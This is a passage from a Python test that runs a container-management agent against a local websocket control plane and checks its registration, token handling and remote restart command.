            seen.add(message["type"])
        done.set()

    async def _run():
        async with websockets.serve(control_plane, "127.0.0.1", 0) as server:
            port = server.sockets[0].getsockname()[1]
            config = Config(
                url="ws://127.0.0.1:%d/ws/agent/" % port,
                enrollment_token="enroll-token",
                hostname="web-01",
                state_dir=str(tmp_path / "state"),
                heartbeat_interval=0.05,
                backoff_initial=0.05,
            )
            agent = Agent(config, docker_client=docker_client)
            runner = asyncio.ensure_future(agent.run_forever())
            try:
                await asyncio.wait_for(done.wait(), timeout=10)
            finally:
                runner.cancel()
                await asyncio.gather(runner, return_exceptions=True)
            return agent

    agent = asyncio.run(_run())
    assert received[0]["type"] == "register"
    assert received[0]["payload"]["auth_token"] == "enroll-token"
    result = next(m for m in received if m["type"] == "command_result")
    assert result["request_id"] == "r1" and result["payload"]["ok"] is True
    container.restart.assert_called_once()
    assert agent.auth_token == "issued"
